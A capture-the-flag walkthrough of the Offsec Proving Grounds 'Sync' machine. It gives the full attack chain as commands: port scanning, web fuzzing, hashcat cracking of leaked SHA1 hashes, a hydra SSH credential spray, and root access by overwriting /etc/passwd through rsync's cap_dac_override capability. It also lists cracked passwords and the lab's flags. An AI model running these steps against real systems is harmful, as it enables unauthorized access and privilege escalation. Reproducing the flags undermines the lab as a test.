---
layout: post
title: "Offsec Proving Grounds - Sync Walkthrough"
subtitle: "Easy Difficulty"
date: 2025-12-01
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, ftp-anon, sha1-crack, smb-enum, hydra]
img: ""
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**sync** — Linux · Easy Difficulty

Attack surface: ftp-anon, sha1-crack, smb-enum, hydra, linux-capabilities, cap_dac_override.

**local.txt:** `proof.txt flag: d296127245ccdf0e33696ffd7e718b35`
**proof.txt:** `d296127245ccdf0e33696ffd7e718b35`

## Vulnerabilities

| Vulnerability | Service | Impact |
|--------------|---------|--------|
| Cleartext password hashes in log.txt | Apache HTTP (port 80) | SSH creds via hashcat |
| rsync cap_dac_override capability | /usr/bin/rsync | Root via /etc/passwd overwrite |

## Findings

**Attack chain:**

1. Nmap → ports 21 (FTP anon), 22 (SSH), 80 (Apache Nicepage), 139/445 (Samba)
2. Web fuzzing → `log.txt` → SHA1 password hashes embedded in login logs
3. hashcat (mode 100) → `1ntrospect`, `(potatoes)13`
4. enum4linux → username list (rowan, douglas, thomas, alice, etc.)
5. hydra SSH spray → `rowan:1ntrospect`
6. SSH as rowan → getcap → rsync `cap_dac_override=ep`
7. rsync /etc/passwd → edit root hash → rsync back → su root

---

# Recon

## Port Scan

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | vsftpd 3.0.5 (anonymous login, backup1.zip + backup2.zip) |
| 22 | SSH | OpenSSH 8.9p1 Ubuntu |
| 80 | HTTP | Apache 2.4.52 (Nicepage 4.17.10) |
| 139/445 | SMB | Samba smbd 4 |

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

---

## Enumeration

### FTP (port 21)

Anonymous login allowed. Downloaded `backup1.zip` and `backup2.zip` — both were decoys with no useful content.

### Web — Directory Fuzzing

```bash
dirb http://192.168.120.126 /usr/share/wordlists/dirb/common.txt -X .txt
```

Found: `errors.txt`, `log.txt`, `records.txt`, `usercontrols.txt`

`log.txt` contained login audit records with SHA1 hashes embedded:

```
ch_passwd=yes;...;user=87;hash=5ed04b851c081cce9465b62df4e04ef80eddbba9
```

Extracted three hashes:

```
8c9fb39ed5d1edadc4ea8dad49592bc053d2ee6a
c0def0c4f7f5dc2946a8e0e8357692abaefb22d9
5ed04b851c081cce9465b62df4e04ef80eddbba9
```

### SMB — Username Enumeration

```bash
enum4linux 192.168.120.126
```

Returned local Unix users: rowan, douglas, thomas, alice, arlene, megan, kim, mark, norman, craig, bradley, gilbert, louise, liz, nicola, david, robert, lee, brendan

---

## Users & Credentials

| User | Password | Source |
|------|----------|--------|
| rowan | `1ntrospect` | SHA1 hash from log.txt → hashcat |

---

## Initial Foothold

### Hash Cracking

```bash
hashcat -m 100 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt
# c0def0c4f7f5dc2946a8e0e8357692abaefb22d9 → 1ntrospect
# 5ed04b851c081cce9465b62df4e04ef80eddbba9 → (potatoes)13
```

### SSH Credential Spray

```bash
hydra -L users.txt -P passwords.txt 192.168.120.126 ssh -t 4
# rowan:1ntrospect
```

```bash
ssh rowan@192.168.120.126
```

---

## Privilege Escalation

### rsync cap_dac_override

```bash
getcap -r / 2>/dev/null
# /usr/bin/rsync cap_dac_override=ep
```

`cap_dac_override` bypasses all file permission checks — rsync can read and write any file regardless of ownership, equivalent to running as root for file access.

```bash
# Copy /etc/passwd locally
rsync /etc/passwd ./passwd

# Generate a password hash
openssl passwd root123
# $1$lcRSga7b$mHBar.chRU1rXTpezTMJp.

# Edit passwd — replace root's x with the hash
nano passwd
# Change: root:x:0:0:root:/root:/bin/bash
# To:     root:$1$lcRSga7b$mHBar.chRU1rXTpezTMJp.:0:0:root:/root:/bin/bash

# Overwrite /etc/passwd
rsync passwd /etc/passwd

su root
# password: root123
```

```bash
hostname && whoami && cat /root/proof.txt && ip a
```
